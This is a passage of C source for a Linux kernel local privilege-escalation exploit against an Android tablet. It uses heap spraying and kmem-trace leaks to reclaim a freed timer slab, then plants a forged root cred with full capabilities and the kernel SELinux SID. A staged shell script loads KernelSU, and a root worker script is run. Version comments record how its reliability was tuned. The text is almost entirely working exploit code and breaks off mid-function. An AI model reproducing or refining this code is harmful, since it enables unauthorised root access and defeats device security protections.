        "[ -x \"$KSUD\" ] || KSUD=/data/local/tmp/ksud\n"
        "[ -x \"$KSUD\" ] || KSUD=/data/adb/ksu/bin/ksud\n"
        "if [ ! -x \"$KSUD\" ]; then echo '[ksu] ksud missing'; exit 1; fi\n"
        "echo \"[ksu] ksud=$KSUD version=$(\"$KSUD\" --version 2>&1 | head -1)\"\n"
        "\"$KSUD\" late-load --allow-shell "
        "--package-name $PKG\n"
        "echo \"[ksu] late-load rc=$?\"\n"
        "i=0\n"
        "while [ $i -lt 50 ]; do\n"
        "  grep -q '^kernelsu ' /proc/modules && break\n"
        "  i=$((i+1)); sleep 0.1\n"
        "done\n"
        "if grep -q '^kernelsu ' /proc/modules; then echo KSU_LOADED; "
        "else echo KSU_MISSING; fi\n"
        "echo 1 > /sys/fs/selinux/enforce 2>/dev/null\n"
        "echo \"[ksu] enforce=$(getenforce)\"\n";
    ssize_t n;
    int fd, rc = 0;

    fd = open("/data/local/tmp/ksu_stage.sh",
              O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (fd < 0)
        return -1;
    n = write(fd, script, sizeof(script) - 1);
    if (n != (ssize_t)(sizeof(script) - 1))
        rc = -1;
    if (close(fd))
        rc = -1;
    if (chmod("/data/local/tmp/ksu_stage.sh", 0755))
        rc = -1;
    return rc;
}

/*
 * -2 means the sysctl could not be read at all (SELinux/DAC), which is not
 * the same thing as the kernel shipping panic_on_warn=-1.
 */
/*
 * v46: /sys/fs/selinux/enforce is readable from the shell domain (getenforce
 * works), and sel_read_enforce() does not test selinux_initialized(), so this
 * still reports the truth after the plant zeroed that flag.
 */
static int read_selinux_enforce(void)
{
    FILE *f = fopen("/sys/fs/selinux/enforce", "r");
    int value = -2;

    if (f)
    {
        if (fscanf(f, "%d", &value) != 1)
            value = -2;
        fclose(f);
    }
    return value;
}

static int read_panic_on_warn(void)
{
    FILE *f = fopen("/proc/sys/kernel/panic_on_warn", "r");
    int value = -2;

    if (f)
    {
        if (fscanf(f, "%d", &value) != 1)
            value = -2;
        fclose(f);
    }
    logf("[ksu] panic_on_warn=%d%s\n", value,
         value == -2 ? " (unreadable)" : "");
    return value;
}

struct plant_res
{
    unsigned long long A;
    int ok;
    int retry;
};


/*
 * v40: keep the planted cred alive across the later zero plants.
 *
 * The fake cred lives inside a sprayed slab page, and every stage after
 * the install (selinux, panic_on_warn, fake_uid, fake_euid) sprays the
 * same slab again with an all zero payload.  When one of those sprays
 * lands on the same page, the cred is wiped: security becomes NULL and
 * the child's first LSM using syscall dereferences it -> kernel panic ->
 * the tablet reboots.  Upstream does not do this; our own fork already
 * solved it with copy_back().  Here the saved bytes are written back into
 * the new payload, so the page always carries the full cred again.
 */
static unsigned char g_fake_cred_copy[0x100];
static size_t g_fake_cred_copy_len;
static unsigned long long g_fake_cred_addr;
static unsigned char g_fake_blob_copy[0x40];
static size_t g_fake_blob_copy_len;
static unsigned long long g_fake_blob_addr;
static int g_fake_cred_valid;

static void copy_back(unsigned char *payload, unsigned long long base,
                      unsigned long long src_addr,
                      const unsigned char *src, size_t len)
{
    size_t off, skip, n;

    if (src_addr >= base)
    {
        off = (size_t)(src_addr - base);
        skip = 0;
    }
    else
    {
        off = 0;
        skip = (size_t)(base - src_addr);
    }
    if (off >= SOCKBUF || skip >= len)
        return;
    n = len - skip;
    if (off + n > SOCKBUF)
        n = SOCKBUF - off;
    if (n)
        memcpy(payload + off, src + skip, n);
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw);

static int stage_write(unsigned long long target, int mode,
                       const char *what, unsigned char *raw,
                       struct plant_res *out)
{
    struct plant_res r;

    for (int attempt = 1; attempt <= 3; attempt++)
    {
        memset(&r, 0, sizeof(r));
        logf("[+] stage %s target=%#llx mode=%s attempt=%d\n", what, target,
             mode == 2 ? "fake" : "zero", attempt);
        run_plant(target, 1, mode, &r, raw);
        if (r.ok)
        {
            if (out)
                *out = r;
            return 0;
        }
        if (!r.retry)
        {
            logf("[-] stage %s failed\n", what);
            return -1;
        }
    }
    logf("[-] stage %s exhausted retries\n", what);
    return -1;
}

#define SPRAY_THREADS 8
#define SPRAY_SOCKS 2048
#define SPRAY_PRE 2000
#define SPRAY_POST 10000
static _Atomic int g_burst, g_burst2, g_stop_spray;
static int g_pool[SPRAY_SOCKS][2];
static int g_pool_n;
static int g_rawfd[8] = {-1, -1, -1, -1, -1, -1, -1, -1};
static _Atomic int g_spray_tids[SPRAY_THREADS];

struct spray_arg
{
    unsigned char *payload;
    int sock_first, sock_count, cpu, idx;
};

static int ensure_pool(void)
{
    int snd = 16 << 20;

    if (!g_pool_n)
    {
        for (int i = 0; i < SPRAY_SOCKS; i++)
        {
            if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
                break;
            setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
            setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
            g_pool_n++;
        }
    }
    if (g_pool_n < SPRAY_THREADS * 32)
    {
        logf("[-] only %d spray sockets (need %d)\n", g_pool_n,
             SPRAY_THREADS * 32);
        return -1;
    }
    logf("[+] spray pool=%d sockets, %d per thread\n", g_pool_n,
         g_pool_n / SPRAY_THREADS);
    return 0;
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
 * A page_alloc for the victim pfn is only a hit if one of our spray threads
 * performed it.  A system allocation can take the freed page first; reaping
 * that node would treat the system page contents as an rb_node and panic.
 */
static int scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        int pid;

        if (u64(b, i) != pfn || (int)u32(b, i + 8) != 1)
            continue;
        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        pid = (int)u32(b, i - 4);
        for (int j = 0; j < SPRAY_THREADS; j++)
            if (pid == atomic_load(&g_spray_tids[j]))
                return 1;
    }
    return 0;
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin(a->cpu);
    while (!atomic_load(&g_burst))
    {
        /* Failure paths join these threads without releasing them. */
        if (atomic_load(&g_stop_spray))
            return NULL;
        sched_yield();
    }
    /* Phase 1 runs before the target execs; it catches an early free. */
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    /* Phase 2 is released when the parent sees the victim page free. */
    while (!atomic_load(&g_burst2) && !atomic_load(&g_stop_spray))
        sched_yield();
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE + SPRAY_POST)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    return NULL;
}

static void spray_join(pthread_t *th, const int *created)
{
    for (int i = 0; i < SPRAY_THREADS; i++)
        if (created[i])
            (void)pthread_join(th[i], NULL);
}

static void close_pipe(int p[2])
{
    for (int i = 0; i < 2; i++)
        if (p[i] >= 0)
        {
            close(p[i]);
            p[i] = -1;
        }
}

static void close_timer_go(void)
{
    if (g_timer_go_w >= 0)
    {
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    int created[SPRAY_THREADS] = {0};
    int ready_p[2] = {-1, -1}, ack_p[2] = {-1, -1};
    int tid_p[2] = {-1, -1}, timer_go[2] = {-1, -1};
    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go))
    {
        logf("[-] plant%d pipe failed\n", tag);
        close_pipe(ready_p);
        close_pipe(ack_p);
        close_pipe(tid_p);
        close_pipe(timer_go);
        return;
    }
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed\n", tag);
        close_pipe(ready_p);
        close_pipe(ack_p);
        close_pipe(tid_p);
        close_pipe(timer_go);
        return;
    }
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    ready_p[1] = -1;
    close(ack_p[0]);
    ack_p[0] = -1;
    close(tid_p[1]);
    tid_p[1] = -1;
    close(timer_go[0]);
    timer_go[0] = -1;
    g_timer_go_w = timer_go[1];
    timer_go[1] = -1;
    char ch;
    int ready = read(ready_p[0], &ch, 1) == 1;
    close(ready_p[0]);
    ready_p[0] = -1;
    if (!ready)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        close_pipe(ack_p);
        close_pipe(tid_p);
        close_timer_go();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        res->retry = 1;
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    close(ack_p[1]);
    ack_p[1] = -1;
    int etid = 0;
    int got_tid = read(tid_p[0], &etid, sizeof(etid)) == sizeof(etid);
    close(tid_p[0]);
    tid_p[0] = -1;
    if (!got_tid)
        logf("[-] exec tid not received\n");

    /*
     * The exec thread is paused after creating its 4096 timers.  Capture V,
     * the slab pfn and the linear-map base now, before the exec/free, so the
     * spray is already running when the victim slab returns to the buddy.
     */
    long n = read_cpu(g_cpu, raw, 48u << 20);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0;

    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (!nrec || !site0)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim not captured (recs=%d)\n", tag, nrec);
        close_timer_go();
        res->retry = 1;
        return;
    }
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (!base)
            base = g_base;
        if (!base || base < 0xffffff0000000000ULL ||
            base > 0xffffffc000000000ULL)
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            close_timer_go();
            res->retry = 1;
            return;
        }
        g_base = base;
        /*
         * The linear map is [base, 0xffffffc000000000) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= VICTIM_IDX)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        close_timer_go();
        res->retry = 1;
        return;
    }
    V = kept[VICTIM_IDX];
    vslab = V & ~0x1fffULL;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & ~0x1fffULL) == vslab)
            slab_own++;
    /*
     * The victim slab must be ours end to end: a single foreign k_itimer in
     * the same 8 KiB page keeps it off the buddy list forever, so the burst
     * can never see it (free_seen=0).  Draw again instead of racing a page
     * that cannot free.
     */
    if (slab_own < (int)(0x2000 / TIMER_ALLOC))
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim slab shared (%d/%d own); retryable\n",
             tag, slab_own, (int)(0x2000 / TIMER_ALLOC));
        close_timer_go();
        res->retry = 1;
        return;
    }
    pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~1ULL;
    /*
     * KASLR places the image inside a 4 GiB window, so the slide is the low
     * 32 bits of the call-site delta.  Vendor kernels may store call_site in
     * a 4-byte ftrace field (android15-8), leaving the high half garbage; a
     * result that is not 2 MiB aligned is unusable and must not feed the
     * static addresses embedded in the fake cred.
     */
    {
        unsigned long long slide = 0, base = 0;

        if (slide_from_site(site0, &slide, &base))
        {
            if (g_slide && g_slide != slide)
                logf("[!] plant%d slide changed %#llx -> %#llx (site0=%#llx)\n",
                     tag, g_slide, slide, site0);
            g_slide = slide;
            g_img_base = base;
            g_slide_full = 1;
        }
        else if (mode == 2)
        {
            /* The exec never ran, so the target can be reaped safely. */
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            close_timer_go();
            logf("[-] plant%d unusable 64-bit slide (site0=%#llx low32=%#llx); "
                 "retryable\n", tag, site0, slide);
            res->retry = 1;
            return;
        }
        else
            logf("[!] plant%d unusable 64-bit slide (site0=%#llx low32=%#llx); "
                 "keeping %#llx\n", tag, site0, slide, g_slide);
    }

    {
        size_t off = (size_t)((V & 0x1fff) + 0x78);

        /*
         * v47: calloc, not malloc.  The cred fields v46 never wrote -
         * jit_keyring at +0x50 and the four key pointers at +0x58..+0x70 -
         * were uninitialised heap bytes, so the forged cred carried garbage
         * pointers that anything walking the cred could dereference.
         */
        payload = calloc(1, SOCKBUF);
        if (!payload)
        {
            close_timer_go();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            return;
        }
        if (mode == 2)
        {
            unsigned long long page = V & ~0x1fffULL;
            unsigned long long *c = (unsigned long long *)(payload + off);
            size_t blob = 0, cand[] = {0x1f00, 0x1000, 0x1800, 0x800,
                                       0x100, 0x0};
            int fit = 0;

            if (off + CRED_REQ > 0x2000)
            {
                logf("[-] plant%d fake cred spills off=%#zx; retryable\n",
                     tag, off);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                close_timer_go();
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + 0x40 > 0x2000)
                    continue;
                if (b + 0x40 <= off || off + CRED_REQ <= b)
                {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                close_timer_go();
                res->retry = 1;
                return;
            }
            build_payload(payload, off, V + 0x78, target);
            if (g_fake_cred_valid)
            {
                unsigned long long p0 = V & ~0x1fffULL;

                copy_back(payload, p0, g_fake_cred_addr,
                          g_fake_cred_copy, g_fake_cred_copy_len);
                copy_back(payload, p0, g_fake_blob_addr,
                          g_fake_blob_copy, g_fake_blob_copy_len);
            }
            /* rb_erase dirties uid/gid (c[1]) and leaves the erase target
             * in c[2]; the later zero plants repair both.  6.1's 4-byte
             * usage puts euid in c[2] as well, hence its own euid write. */
            c[3] = 0; /* euid/egid */
            c[4] = 0; /* fsuid/fsgid */
            if (CRED_UID_OFF == 8)
            {
                c[5] = 0; /* securebits */
                for (int i = 6; i <= 10; i++)
                    c[i] = FULLCAP; /* inh/prm/eff/bset/ambient */
            }
            else
            {
                for (int i = 5; i <= 9; i++)
                    c[i] = FULLCAP; /* inh/prm/eff/bset/ambient */
            }
            {
                size_t sec = CRED_UID_OFF == 8 ? 0x80 : 0x78;
                unsigned long long secp = g_orig_blob ? g_orig_blob
                                                      : page + blob;

                *(unsigned long long *)(payload + off + sec) = secp;
                *(unsigned long long *)(payload + off + sec + 8) =
                    ROOT_USER_STATIC + g_slide;
                *(unsigned long long *)(payload + off + sec + 16) =
                    INIT_USER_NS_STATIC + g_slide;
                *(unsigned long long *)(payload + off + sec + 24) =
                    INIT_UCOUNTS_STATIC + g_slide;
                *(unsigned long long *)(payload + off + sec + 32) =
                    INIT_GROUPS_STATIC + g_slide;
            }
            /* SELinux's cred blob offset comes from the profile: 0 when it
             * is the only cred blob, 8 when landlock precedes it. */
            /*
             * v38: fill the whole blob, not just osid/sid at the profile
             * offset.  This kernel has a vendor LSM (struct vivo_cred, 8
             * bytes) in front of SELinux, so the tsec starts at blob+0x08
             * here (blob+0x18 on the sibling build the profile was taken
             * from).  Filling all 64 bytes with the kernel sid makes the
             * tsec all 1 no matter where the vendor LSM put it, and keeps
             * exec_sid != 0 so the exec does not fall back to
             * security_transition_sid.
             */
            /*
             * v47: only the SELinux tsec gets the kernel sid.  The vendor
             * LSM part in front of it (struct vivo_cred, rsc_alloc at
             * blob+0, 8 bytes) stays 0 - v46 filled all 64 bytes with 1,
             * which left rsc_alloc = 0x0000000100000001, a bogus pointer,
             * and the vendor module killed the child on the syscall exit
             * path before it could report.  The tsec itself is 0x18 bytes
             * at blob+0x08 on this build.
             */
            for (int i = 2; i < 8; i++)
                *(unsigned int *)(payload + blob + i * 4) = SELINUX_SID_KERNEL;
            /* v40: remember the planted bytes so later plants can restore them. */
            memcpy(g_fake_cred_copy, payload + off, CRED_REQ);
            g_fake_cred_copy_len = CRED_REQ;
            memcpy(g_fake_blob_copy, payload + blob, 0x40);
            g_fake_blob_copy_len = 0x40;
            g_fake_cred_addr = page + off;
            g_fake_blob_addr = page + blob;
            g_fake_cred_valid = 1;
            logf("[+] plant%d fake cred off=%#zx blob=%#zx sec=%#llx (%s)\n",
                 tag, off, blob,
                 g_orig_blob ? g_orig_blob : page + blob,
                 g_orig_blob ? "original lsm blob" : "own blob, vendor part 0");
        }
        else
        {
            build_payload(payload, off, 0, target);
            /* v40: do not let this zero spray wipe the planted cred. */
            if (g_fake_cred_valid)
            {
                unsigned long long p0 = V & ~0x1fffULL;

                copy_back(payload, p0, g_fake_cred_addr,
                          g_fake_cred_copy, g_fake_cred_copy_len);
                copy_back(payload, p0, g_fake_blob_addr,
                          g_fake_blob_copy, g_fake_blob_copy_len);
            }
        }
        slab_usage("pre-exec");
        logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx slide=%#llx "
             "img=%#llx site0=%#llx recs=%d slab_own=%d/%d base=%#llx\n",
             tag, V, V + 0x78, pfn, slab_pfn, g_slide, g_img_base, site0,
             nrec, slab_own, (int)(0x2000 / TIMER_ALLOC), g_base);
    }

    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    {
        int per = g_pool_n / SPRAY_THREADS;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = i;
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            if (pthread_create(&th[i], NULL, spray_thread, &args[i]) == 0)
                created[i] = 1;
        }
    }
    /*
     * Release the race without spray CPU contention; V is already captured,
     * so the burst can start immediately after the zombie appears.
     */
    logf("[+] plant%d spray armed, releasing target\n", tag);
    long go_ms = now_ms();
    if (g_timer_go_w >= 0)
    {
        ssize_t wn;
        int werr = 0;

        do
            wn = write(g_timer_go_w, "x", 1);
        while (wn < 0 && errno == EINTR);
        if (wn != 1)
            werr = errno;
        close_timer_go();
        if (wn != 1)
        {
            /* No go byte reached the target, so its exec never started and
             * no stale node exists.  Reap it and retry. */
            logf("[-] plant%d timer go failed errno=%d; retryable\n", tag, werr);
            atomic_store(&g_stop_spray, 1);
            atomic_store(&g_burst2, 1);
            spray_join(th, created);
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            free(payload);
            payload = NULL;
            res->retry = 1;
            return;
        }
    }

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        spray_join(th, created);
        trace_stop();
        logf("[-] plant%d no zombie after %ldms; holding child\n", tag,
             now_ms() - go_ms);
        g_held++;
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d after %ldms\n",
         tag, T, etid, si.si_code, si.si_status, now_ms() - go_ms);
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        spray_join(th, created);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            /* execve succeeded: no stale node, safe to reap and retry. */
            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        g_held++;
        return;
    }
    atomic_store(&g_burst, 1);
    /*
     * Phase 1 is already spraying.  When the victim page is freed, release
     * phase 2 immediately; detecting the free before the allocation would
     * otherwise leave the page to the next caller.
     */
    long t1 = now_ms();
    int hit = 0;

    while (!hit && now_ms() - t1 < 15000)
    {
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

            if (m <= 0)
                continue;
            if (scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            {
                hit = 1;
            }
            else if (!free_seen &&
                     scan_page_free(raw, (size_t)m, slab_pfn))
            {
                free_seen = 1;
                atomic_store(&g_burst2, 1);
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    spray_join(th, created);
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0 && scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            hit = 1;
    }
    logf("[+] plant%d free_seen=%d burst hit=%d after %ldms\n",
         tag, free_seen, hit, now_ms() - t1);
    if (!hit)
    {
        logf("[-] plant%d burst missed; holding zombie, retryable\n", tag);
        g_held++;
        res->retry = 1;
        free(payload);
        return;
    }

    usleep(1000);
    int st = 0;
    waitpid(T, &st, 0);
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->A = V + 0x78;
    res->ok = 1;
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : "zero", target);
    free(payload);
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, hello = 0, tc = 0;
        unsigned long long R = 0, site = 0, task = 0;

        if (pipe(go) || pipe(st))
            return 0;
        /*
         * Start tracing before fork so copy_process()'s task_struct
         * allocation is in the buffer.  The exec cred allocation follows.
         */
        trace_start();
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                const char *cmode = shell_mode ? "shell" : (g_fake_stage ? "fake" : "verify");
                char *const av[] = {(char *)"/proc/self/exe", (char *)"wait",
                                    (char *)cmode, NULL};
                char *const ep[] = {(char *)"PATH=/system/bin:/system/xbin", NULL};

                execve("/proc/self/exe", av, ep);
            }
            _exit(127);
        }
        if (p < 0)
        {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R,
                                 &g_orig_blob);
            tc = scan_task_allocs(raw, (size_t)n, getpid(), &task);
        }
        if (R && (!g_fake_stage || task))
        {
            struct pollfd pf = {.fd = st[0], .events = POLLIN};

            if (poll(&pf, 1, 2000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO)
            {
                logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                     "recs=%d task=%#llx task_recs=%d\n",
                     attempt, p, R, site & 0x1fffff, c, task, tc);
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                *task_out = task;
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
             "task=%#llx task_recs=%d failed\n",
             attempt, p, R, hello, c, task, tc);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

static int wait_child_main(const char *mode)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    pin(g_cpu);
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (read(3, &ch, 1) != 1)
        _exit(131);
    close(3);

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    /*
     * v37: the report goes out BEFORE anything else touches the file
     * system.  The child dies silently on this device right after the
     * cred swap, so the one bit that matters is whether the child is
     * still alive once task->cred points at the forged cred.  A write to
     * the already open pipe does no path lookup and no LSM inode check,
     * so it is the safest possible probe.  The parent now knows:
     *   report seen  -> the cred swap worked, the child is alive
     *   no report    -> the child died inside/just after the swap
     */
    {
        ssize_t w = write(4, &rep, sizeof(rep));
        int werr = w < 0 ? errno : 0;

        logf("[child] woke uid=%d euid=%d report=%zd errno=%d\n",
             rep.uid, rep.euid, w, werr);
        fflush(stdout);
    }
    if (rep.uid != 0)
    {
        rep.setuid_ret = -1;
        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[-] child uid is not 0: cred write did not land\n");
        fflush(stdout);
        _exit(3);
    }

    if (!strcmp(mode, "fake"))
    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};
        int st = 0;
        pid_t w;

        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[fake] child uid=%d euid=%d; forking worker\n",
             rep.uid, rep.euid);
        {
            /*
             * v48: the worker's caps come from cap_bset at execve, so log
             * what the patched cred actually carries.
             */
            struct { unsigned int version; int pid; } hdr = {0x20080522, 0};
            unsigned int data[6] = {0};
            FILE *f;
            char line[256];

            if (syscall(SYS_capget, &hdr, data) == 0)
                logf("[fake] caps eff=%#x prm=%#x inh=%#x\n",
                     data[0], data[1], data[2]);
            else
                logf("[fake] capget failed errno=%d\n", errno);
            f = fopen("/proc/self/status", "r");
            if (f)
            {
                while (fgets(line, sizeof(line), f))
                    if (!strncmp(line, "CapBnd:", 7) ||
                        !strncmp(line, "CapEff:", 7) ||
                        !strncmp(line, "Uid:", 4))
                        logf("[fake] %s", line);
                fclose(f);
            }
            fflush(stdout);
        }
        w = fork();
        if (w == 0)
        {
            char *const av[] = {(char *)"sh",
                                (char *)"/data/local/tmp/root_runner.sh", NULL};

            execve("/system/bin/sh", av, envp);
            logf("[-] fake worker execve failed errno=%d\n", errno);
            fflush(stdout);
            _exit(127);
        }
        if (w > 0)
            waitpid(w, &st, 0);
        else
            logf("[-] fake worker fork failed errno=%d\n", errno);
        logf("[fake] worker exit=%#x\n", st);
        fflush(stdout);
        _exit(0);
    }

    /*
     * Plant 1 zeroes uid+gid only; egid is still 2000.  If it stays that way
     * across execve(), cap_bprm's setgid downgrade intersects permitted with
     * the old (empty) set and the expanded bset never becomes effective.
     */
    errno = 0;
    {
        long sg = syscall(SYS_setresgid, 0, 0, 0);

        logf("[child] setresgid(0)=%ld errno=%d\n", sg, errno);
    }
    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
         rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0)
    {
        logf("[-] setuid(0) failed; not running a shell\n");
        _exit(4);
    }

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};

